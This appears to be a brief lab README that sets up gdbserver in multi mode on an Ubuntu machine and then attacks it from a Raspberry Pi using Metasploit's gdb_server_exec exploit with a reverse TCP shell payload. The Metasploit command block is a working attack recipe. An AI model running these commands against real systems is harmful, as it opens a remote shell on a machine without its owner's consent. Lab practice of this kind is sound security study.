# Ubuntu system
* Install gdbserver ubuntu.
* Start gdbserver using the command:
```
gdbserver --multi host:port
```

# Raspberry pi

* [Install metasploit on raspbian.](https://null-byte.wonderhowto.com/how-to/raspberry-pi-metasploit-0167798/)
* Make sure that the raspbian has the latest ruby installed (>=2.2), if not uninstall ruby and reinstall the latest version again.
* Start metasploit.
```
./msfconsole
use exploit/multi/gdb/gdb_server_exec
set TARGET 0
set payload linux/x64/shell_reverse_tcp
show options
set RHOST ...
set RPORT ...
set LHOST ...
exploit
```